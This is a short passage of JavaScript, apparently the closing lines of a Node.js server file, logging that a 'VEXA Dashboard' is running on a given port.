  console.log(`VEXA Dashboard running on port ${PORT}`);
});
